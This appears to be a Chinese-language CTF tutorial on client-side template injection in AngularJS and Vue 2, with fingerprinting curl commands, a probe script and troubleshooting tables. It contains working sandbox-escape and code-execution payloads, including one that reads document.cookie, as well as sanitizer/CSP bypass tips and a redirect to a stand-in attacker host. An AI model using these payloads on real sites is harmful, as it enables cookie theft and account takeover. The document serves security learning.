---
title: CTF Web - 客户端模板注入（AngularJS / Vue 的 CSTI）
categories: ["web"]
topics:
  - AngularJS 1.x 的插值与自动引导
  - $eval 与表达式沙箱逃逸史
  - Vue 2 的 v-html 与 template 编译差异
  - sanitizer 与 CSP 的交互
  - DOM XSS 升级为 CSTI
  - 插值探测与版本指纹
signals:
  - "{{7*7}}"
  - "ng-app"
  - "angular"
  - "v-html"
  - "csti"
  - "template injection"
  - "scope()"
load_when: 页面把用户输入插入 DOM 且出现 AngularJS/Vue 特征，怀疑客户端模板注入（CSTI）时加载。
---
# 客户端模板注入：AngularJS 与 Vue 的 CSTI

> **适用版本**: AngularJS 1.0–1.8.3（1.8.x 为最后分支，官方支持已于 2021 年底结束）；Vue 2.6–2.7 完整版 `vue.js`；实测环境 Python 3.12.6
> **最后更新** 2026-12-04
> **覆盖**: `{{ }}` 激活条件、`$eval` 与沙箱历史、`v-html` 与运行时编译的差异、sanitizer/CSP 交互、DOM XSS→CSTI 升级链
> **参考**: 见文末「参考来源」

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

### 第一信号

- 页面里出现 `ng-app`、`ng-controller`、`ng-model`、`data-ng-*`，或 HTML 上带 `ng-version="1.x.y"`。
- 引入了 `angular.min.js` / `angular.js` / `vue.js`（不是 `vue.runtime.js`）——后者决定模板能否在浏览器里编译。
- 输入回显到 DOM 后，`{{7*7}}` 变成 `49`；或 DOM 里留下 `<div ng-app>` 而页面行为异常。

### 5 分钟检查命令

```bash
TARGET=https://10.10.10.20
# 1) 框架与版本
curl -s "$TARGET/" | grep -oE 'angular[.-]?(js)?[/-]?[0-9]+\.[0-9]+\.[0-9]+|ng-version="[0-9.]+"|vue[@/][0-9.]+' | sort -u
curl -s "$TARGET/" | grep -oE 'vue(\.runtime)?(\.min)?\.js|angular(\.min)?\.js' | sort -u
# 2) 插值反射点：把 payload 放进所有可疑参数
for q in q search name msg; do
  printf '%s -> ' "$q"
  curl -s "$TARGET/?$q=%7B%7B7*7%7D%7D" | grep -o '<[^>]*49[^>]*>' | head -1 || echo 'no-hit'
done
# 3) 该页面是否把参数原样塞进 innerHTML（DOM XSS 前提）
curl -s "$TARGET/?q=%3Cb%20id%3Dprobe%3Ex%3C%2Fb%3E" | grep -o 'id="probe"' | head -1
```

第 2 条只有**服务端回显**能查；CSTI 的主战场在客户端，用侦察结果决定是否开浏览器看 DOM。

### 现象 / 推断 / 下一步

| 现象 | 推断 | 下一步 |
| --- | --- | --- |
| 页面源码里 `{{7*7}}` 变 `49` | 服务端或 SSR 层就做了模板渲染 | 转服务端模板注入（SSTI）思路，不是 CSTI |
| 源码仍是 `{{7*7}}`，浏览器里显示 49 | 客户端 AngularJS 引导了该节点 | 判定为 CSTI，走 Step 3 |
| 源码与页面都显示 `{{7*7}}` | 未引导（无 `ng-app`）或 CSP 拒绝了 `new Function` | 查 CSP 头、尝试注入 `ng-app` |
| `{{7*7}}` 被转义成 `&#123;&#123;7*7&#125;&#125;` | 输出层做了 HTML 实体编码 | 换插入点（属性、`innerHTML`、URL hash） |

## 核心知识点

### 插值是怎么被激活的

CSTI 的前提是"用户输入进入了会被编译的 DOM"。AngularJS 的编译入口有三个：`ng-app` 属性（自动 bootstrap）、`angular.bootstrap(el, ['mod'])`（手动）、以及 `$compile(el)(scope)`（局部编译）。只有落在这些入口子树里的文本节点，`{{ expr }}` 才会被 `$interpolate` 求值；Vue 则是在 `new Vue({template})`、`Vue.compile()`、或在完整版运行时挂载含模板的 DOM 时编译。

两个关键限制：`ng-app` **只在页面加载时被扫描一次**，运行中动态插入的 `<div ng-app>` 不会自动引导（除非手动调用 `angular.bootstrap`）；Vue 的 `v-html` 只做 `innerHTML` 赋值，**不编译**其中的 `{{ }}`。

### AngularJS 表达式与 JavaScript 的区别

| 特性 | AngularJS 表达式 | 纯 JS |
| --- | --- | --- |
| 类型强转 | `7*'7'` → `49`（同 JS） | 同左 |
| 允许语句 | 不允许 `if`/`for`/`var`，无分号串语句 | 全支持 |
| 过滤器 | `x \| uppercase`、`x \| json` | 无 |
| 全局对象 | 默认不能直接访问 `window`/`document` | 可以 |
| 作用域链 | `$parent`、`$root` 向上查找 | 无 |
| 延迟求值 | `$eval` 显式求值字符串；`$evalAsync` 进摘要循环 | `eval` 已不推荐 |

`$eval` 出现在模板里就是 `{{$eval('7*7')}}`（对当前 scope 调用 `$scope.$eval`），这是理解"为什么沙箱逃逸都靠 `$eval`"的钥匙：它把"表达式"升级成"可再求值的字符串"，从而绕开表达式语法本身的限制。

### 沙箱历史与 payload 代际

| AngularJS 版本 | 沙箱状态 | 代表 payload |
| --- | --- | --- |
| 1.0–1.2 | 宽松/无沙箱 | `{{constructor.constructor('alert(1)')()}}` |
| 1.3–1.5 | 表达式沙箱（禁止 `constructor`、限制原型访问） | `{{'a'.constructor.prototype.charAt=[].join;$eval('x=1} } };alert(1)//');}}` |
| 1.6–1.8 | **移除表达式沙箱**（1.6.0 changelog） | `{{constructor.constructor('alert(1)')()}}` 恢复可用 |

1.6 移除沙箱是个反直觉的结论：**升级后反而更容易被打**。判断目标版本比记 payload 更重要——1.5.x 需要 `$eval` 逃逸，1.6+ 直接 `constructor.constructor` 即可。

### Vue 2：v-html 不编译，template 才编译

| 场景 | 是否编译 `{{ }}` | 说明 |
| --- | --- | --- |
| `v-html="userInput"` | 否 | 等价 `el.innerHTML = userInput`，插入的 `{{ }}` 是死文本 |
| `new Vue({ template: userInput })` | 是 | 需要完整版 `vue.js`（含编译器） |
| `Vue.compile(tpl)` | 是 | 返回 render 函数，需自行 `new Vue({render})` |
| `vue.runtime.js` + 运行时 | 否 | 只有预编译 render，遇到字符串模板直接报错 |

所以 Vue 侧的 CSTI 一般不是"塞 `{{ }}`"，而是"控制 `template` 选项"——常见于把用户输入当 `template` 传给组件的二次封装，或 SSR 端 `renderToString` 前的拼接。Vue 2 的插值定界符是 `{{ }}`，**不是 `${ }`**：`${7*7}` 在 Vue 模板里是普通文本，这一点经常被误判。

### sanitizer 与 CSP 的交互

- **DOMPurify**：默认按 allowlist 过滤标签/属性，也会去掉 `ng-app` 这类自定义属性（除非显式 `ADD_ATTR`）。但**文本节点里的 `{{ }}` 一般不被拦**——它只是文本，是否危险取决于后续是否被插入到会被编译的位置。
- **CSP**：AngularJS 的 `$parse` 用 `new Function` 构造求值函数，因此 `script-src` 里没有 `'unsafe-eval'` 时插值**静默失效**（无报错、无求值）。Vue 2 的运行时编译器同样依赖 `new Function`；预编译的 runtime-only 版本不需要。
- **`ng-csp` 指令**：给 `<html>` 或 `<body>` 加 `ng-csp`（或 `ngCsp`）会让 AngularJS 走不依赖内联样式/eval 的降级路径，排查"CSP 拦截但页面仍渲染"时先看有没有它。

## 攻击链与解题流程

### Step 1：指纹与版本

```bash
TARGET=https://10.10.10.20
curl -s "$TARGET/" | grep -oE 'ng-version="[0-9.]+"|angular[^"]*\.js[^"]*' | sort -u
curl -s "$TARGET/" | grep -oE 'vue(\.runtime)?(\.min)?\.js' | sort -u
curl -sI "$TARGET/" | grep -i 'content-security-policy'
```

**前提**：目标页面返回 HTML 且能看到前端资源引用。
**失败分支**：无特征 → 输入可能来自 XHR/JSON，改看接口响应体的字段是否被渲染；CSP 头存在则记录 `script-src` 是否含 `'unsafe-eval'`。

### Step 2：确认插值是否生效

```bash
TARGET=https://10.10.10.20
curl -s "$TARGET/?q=%7B%7B7*7%7D%7D" | grep -oE '\{\{7\*7\}\}|49' | head -3
curl -s "$TARGET/?q=%3Cb%3Ex%3C%2Fb%3E" | grep -o '<b>x</b>' | head -1
```

**前提**：存在把参数回显到页面的反射点。
**失败分支**：两个都无回显 → 反射点在 DOM（`location.hash`、`document.referrer`、`postMessage`），必须用浏览器 DevTools 观察；可用 `#<b>x</b>` 试 hash sink。

### Step 3：按版本选 payload

```bash
# 1.6+ 直接打（无沙箱）
python3 -c "print('{{' + \"constructor.constructor('alert(1)')\" + '()}}')"
# 1.3–1.5 需沙箱逃逸，模板里先污染 charAt 再 $eval
python3 -c "print('{{' + \"'a'.constructor.prototype.charAt=[].join\" + ';' + \"\$eval('x=1} } };alert(1)//')\" + '}}')"
```

**前提**：Step 2 确认插值生效，且已知版本区间。
**失败分支**：`alert` 被浏览器拦（沙箱 iframe）→ 改 `document.domain`、`location='//attacker.example/'`；页面 CSP 禁 eval → 插值整体失效，放弃 CSTI 转 DOM XSS。

### Step 4：从 DOM XSS 升级到 CSTI

```bash
# 典型 hash sink：页面把 location.hash 塞进 innerHTML，无 ng-app
B="https://10.10.10.20/#"
printf '%s\n' "${B}<img src=x onerror=alert(1)>"
printf '%s\n' "${B}<div ng-app>{{7*7}}</div>"
```

**前提**：存在把用户可控字符串写进 `innerHTML` 的 sink，且页面已加载 angular.js。
**失败分支**：`ng-app` 写入后不生效 → 页面加载时已 bootstrap 过，需改用已存在的已编译节点；或 CSP 拦 eval。

### Step 5：用 scope 拿上下文与 flag

```bash
# 浏览器控制台（AngularJS 1.x）
# angular.element(document.body).scope().$root   -> 根作用域，常能读 user/token/flag
# angular.element(document.querySelector('[ng-app]')).injector().get('$parse')('7*7')
# 1.6+ 直接: {{constructor.constructor('return document.cookie')()}}
cat <<'EOF'
控制台三连：
angular.version.full
angular.element(document.querySelector('[ng-controller]')).scope()
angular.element(document.body).injector().get('$parse')("constructor.constructor('alert(1)')()")
EOF
```

**前提**：CSTI 已可执行任意表达式。
**失败分支**：`scope()` 返回 undefined → 元素不在已编译子树内，改从 `[ng-app]` 或 `[ng-controller]` 取；`injector()` 不可用 → 用 `{{$root.xxx}}` 逐层试探。

## 常见变体与绕过

- **属性位置注入**：`<img src=x onerror={{7*7}}>` 一样会被编译（属性值也是插值点），且常绕过只检查文本的正则。
- **`ng-init` 直接执行**：`<div ng-app ng-init="$root.x=1">{{7*7}}</div>`，`ng-init` 内容是表达式，不需要花括号。
- **过滤器探测**：`{{7*7|json}}`、`{{'a'|uppercase}}` 能精确确认是 AngularJS 而非 Vue/其他模板。
- **Vue 侧的 entry**：控制 `template` 选项（`new Vue({template: input})`）、或 `Vue.compile` 后的 `render`；`v-html` 路线基本无效，别浪费时间。
- **sanitizer 绕过**：如果只删文本节点里的 `{{ }}`，可把载荷放进属性（`onerror={{7*7}}`）或改用 `ng-bind`/`ng-init`；DOMPurify 需要显式 `ADD_ATTR` 才放行 `ng-app`。
- **CSP 交互**：无 `'unsafe-eval'` 时 AngularJS 插值静默失败；此时可找 `ng-csp` 缺失 + JSONP 端点（`/jsonp?cb=...`）作为脚本注入替代路径。

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本 | 安装命令 |
| --- | --- | --- |
| Python | 3.12.6 | 系统自带，`python3 -V`（本机实测，脚本仅用 `re` 标准库） |
| curl | 8.5.0 | `apt-get install -y curl`（本机未实测） |
| AngularJS | 1.5.11 / 1.6.9 | `curl -O https://ajax.googleapis.com/ajax/libs/angularjs/1.6.9/angular.min.js`（**本机未实测**，无出网） |
| Vue | 2.7.16 | `curl -O https://cdn.jsdelivr.net/npm/vue@2.7.16/dist/vue.js`（**本机未实测**） |
| 浏览器验证 | Chromium 120+ | 打开 DevTools → Console 执行 `angular.version.full`（**本机未实测**，仅命令行环境） |

### 最小可复现示例

不用浏览器也能做第一轮筛选：把候选 payload 交给"模拟插值器"，看它是否被求值、是否产出 RCE 原语、以及是否会被"删花括号"清洗器干掉。脚本里的沙箱规则是**简化模型**（不含真实 AngularJS 的解析细节），只用于分类投票：

```python
#!/usr/bin/env python3
# csti_probe.py - 客户端模板插值探测器（模拟 AngularJS / Vue 插值器，纯标准库）
import re

NG = re.compile(r"\{\{(.+?)\}\}")          # AngularJS / Vue 的插值定界符（非贪婪）
SANITIZER = re.compile(r"\{\{.*?\}\}")     # 最常见的"删花括号"清洗器


def eval_expr(expr):
    """模拟表达式求值：只认算术、字符串拼接、$eval 与 constructor 链，其余标记 UNKNOWN"""
    e = expr.strip()
    if "constructor.constructor" in e:
        return "CALL"
    if ".prototype." in e:
        return "PROTO_ESCAPE"
    m = re.fullmatch(r"(\d+)\s*\*\s*'(\d+)'", e)   # JS 会做强类型转换：7*'7' === 49
    if m:
        return str(int(m.group(1)) * int(m.group(2)))
    m = re.fullmatch(r"(\d+)\s*\*\s*(\d+)", e)
    if m:
        return str(int(m.group(1)) * int(m.group(2)))
    m = re.fullmatch(r"(\d+)\s*\+\s*(\d+)", e)
    if m:
        return str(int(m.group(1)) + int(m.group(2)))
    m = re.fullmatch(r"'([^']*)'\s*\+\s*'([^']*)'", e)
    if m:
        return m.group(1) + m.group(2)
    m = re.fullmatch(r"\$eval\('(.+)'\)", e)
    if m:
        return "EVAL[" + eval_expr(m.group(1)) + "]"
    return "UNKNOWN"


def interpolate(s):
    """模拟插值器：把 {{expr}} 换成 <求值结果>，返回 (渲染结果, 命中列表)"""
    hits = []

    def rep(m):
        v = eval_expr(m.group(1))
        hits.append(v)
        return "<" + v + ">"
    return NG.sub(rep, s), hits


def strip_sanitizer(s):
    """模拟只删 {{...}} 的清洗器"""
    return SANITIZER.sub("", s)


def verdict(hits):
    if not hits:
        return "LITERAL"
    if "CALL" in hits or "PROTO_ESCAPE" in hits:
        return "RCE-PRIMITIVE"
    return "EVAL:" + ",".join(hits)


PAYLOADS = [
    "{{7*7}}",
    "{{7*'7'}}",
    "${7*7}",
    "{{constructor.constructor('alert(1)')()}}",
    "{{$eval('7*7')}}",
    "{{'a'.constructor.prototype.charAt=[].join}}",
    "<img src=x onerror={{7*7}}>",
    "<div ng-app>{{7*7}}</div>",
]

print("%-44s %-14s %-12s %-13s %s"
      % ("payload", "angular_ng_app", "vue_v_html", "vue_compile", "strip_then_interp"))
print("-" * 106)
for p in PAYLOADS:
    a = verdict(interpolate(p)[1])
    v_html = verdict([])                      # v-html 只插入 HTML，不编译模板
    vc = verdict(interpolate(p)[1])           # 运行时编译器同样走 {{ }} 插值
    st = verdict(interpolate(strip_sanitizer(p))[1])
    print("%-44s %-14s %-12s %-13s %s" % (p, a, v_html, vc, st))

print()
print("--- 单条判定细节 ---")
for p in PAYLOADS:
    rendered, hits = interpolate(p)
    print("in=%-44s out=%-34s hits=%s" % (p, rendered, hits))

print()
print("--- 清洗器单独验证 ---")
for p in ["{{7*7}}", "<img src=x onerror={{7*7}}>"]:
    out = strip_sanitizer(p)
    print("in=%-28s strip=%-22s still_has_braces=%s" % (p, out, "{{" in out))

print()
print("--- 统计 ---")
csti = [p for p in PAYLOADS if verdict(interpolate(p)[1]) != "LITERAL"]
rce = [p for p in PAYLOADS if verdict(interpolate(p)[1]) == "RCE-PRIMITIVE"]
bypass = [p for p in PAYLOADS if verdict(interpolate(strip_sanitizer(p))[1]) != "LITERAL"]
print("csti_candidates=%d/%d" % (len(csti), len(PAYLOADS)))
print("rce_primitive=%d" % len(rce))
print("survives_strip_sanitizer=%d" % len(bypass))
```

```text
# 期望输出: python3 csti_probe.py
payload                                      angular_ng_app vue_v_html   vue_compile   strip_then_interp
----------------------------------------------------------------------------------------------------------
{{7*7}}                                      EVAL:49        LITERAL      EVAL:49       LITERAL
{{7*'7'}}                                    EVAL:49        LITERAL      EVAL:49       LITERAL
${7*7}                                       LITERAL        LITERAL      LITERAL       LITERAL
{{constructor.constructor('alert(1)')()}}    RCE-PRIMITIVE  LITERAL      RCE-PRIMITIVE LITERAL
{{$eval('7*7')}}                             EVAL:EVAL[49]  LITERAL      EVAL:EVAL[49] LITERAL
{{'a'.constructor.prototype.charAt=[].join}} RCE-PRIMITIVE  LITERAL      RCE-PRIMITIVE LITERAL
<img src=x onerror={{7*7}}>                  EVAL:49        LITERAL      EVAL:49       LITERAL
<div ng-app>{{7*7}}</div>                    EVAL:49        LITERAL      EVAL:49       LITERAL

--- 单条判定细节 ---
in={{7*7}}                                      out=<49>                               hits=['49']
in={{7*'7'}}                                    out=<49>                               hits=['49']
in=${7*7}                                       out=${7*7}                             hits=[]
in={{constructor.constructor('alert(1)')()}}    out=<CALL>                             hits=['CALL']
in={{$eval('7*7')}}                             out=<EVAL[49]>                         hits=['EVAL[49]']
in={{'a'.constructor.prototype.charAt=[].join}} out=<PROTO_ESCAPE>                     hits=['PROTO_ESCAPE']
in=<img src=x onerror={{7*7}}>                  out=<img src=x onerror=<49>>           hits=['49']
in=<div ng-app>{{7*7}}</div>                    out=<div ng-app><49></div>             hits=['49']

--- 清洗器单独验证 ---
in={{7*7}}                      strip=                       still_has_braces=False
in=<img src=x onerror={{7*7}}>  strip=<img src=x onerror=>   still_has_braces=False

--- 统计 ---
csti_candidates=7/8
rce_primitive=2
survives_strip_sanitizer=0
```

三行读法：`${7*7}` 在两类模板里都是 `LITERAL`——它只对 JS 模板字面量有意义，别拿它判定 Vue；`v_html` 列恒为 `LITERAL`，印证 `v-html` 不编译；`strip_then_interp` 列全 `LITERAL` 说明"删花括号"清洗器对纯 `{{ }}` 有效——绕过点在**换插入位置**（属性、`ng-init`、`ng-bind`），而不是在花括号上做文章。

## 易错点与验证

| 现象 | 原因 | 验证方式 |
| --- | --- | --- |
| `{{7*7}}` 原样显示 | 节点不在 `ng-app` 子树里，或从未 bootstrap | Console 里 `angular.element(el).scope()` 是否为 undefined |
| 服务端已渲染成 49 | SSR / 服务端模板，不是 CSTI | 关 JS 直接 curl，看响应体是否含 49 |
| 动态插入 `ng-app` 无效 | 自动引导只在页面加载时扫一次 | 手动 `angular.bootstrap(document.body, [])` 再试 |
| CSP 下插值全静默 | `script-src` 缺 `'unsafe-eval'`，`new Function` 抛错被吞 | 看响应头 CSP，Console 有无 `EvalError` |
| `v-html` 里的 `{{}}` 不执行 | `v-html` 只赋 innerHTML，不编译 | 改控制 `template` 选项重试 |
| 1.6+ 用旧 `$eval` payload 失败 | 沙箱已移除，语法不再需要逃逸 | `angular.version.full` 确认版本后换直接写法 |

## 进阶方向

- **CSP 绕过**：`'unsafe-eval'` 缺失时，AngularJS 仍可从 `angular.element().injector().get('$parse')` 之外找入口；JSONP 回调、`import()`、wasm 编译都是已知替代路径。
- **postMessage 驱动的 CSTI**：接收端把 `event.data` 拼进 `template`/`innerHTML`，可造成无需 URL 参数的注入。
- **Vue SSR 侧**：`renderToString` 前拼接的模板属于服务端模板注入，危害更大，注意 `__proto__` 污染与 `constructor` 访问。
- **1.6 移除沙箱的影响**：老 WAF 规则仍按"1.3–1.5 需要 `$eval`"写，导致 1.6+ 目标被漏判；版本指纹比 payload 字典更重要。
- **与 Trusted Types 的交互**：`require-trusted-types-for 'script'` 会让 `innerHTML` sink 直接抛错，CSTI 的入口被砍掉一半。

## 参考来源

- [AngularJS 官方文档](https://docs.angularjs.org/guide) 访问于 2026-12-04
- [AngularJS $interpolate](https://docs.angularjs.org/api/ng/service/$interpolate) 访问于 2026-12-04
- [AngularJS $compile](https://docs.angularjs.org/api/ng/service/$compile) 访问于 2026-12-04
- [AngularJS CHANGELOG（1.6.0 移除表达式沙箱）](https://github.com/angular/angular.js/blob/master/CHANGELOG.md) 访问于 2026-12-04
- [Vue 2 模板语法](https://v2.vuejs.org/v2/guide/syntax.html) 访问于 2026-12-04
- [Vue 2 v-html 指令](https://v2.vuejs.org/v2/api/#v-html) 访问于 2026-12-04
- [PortSwigger: 客户端模板注入](https://portswigger.net/web-security/client-side-template-injection) 访问于 2026-12-04
- [DOMPurify 项目](https://github.com/cure53/DOMPurify) 访问于 2026-12-04
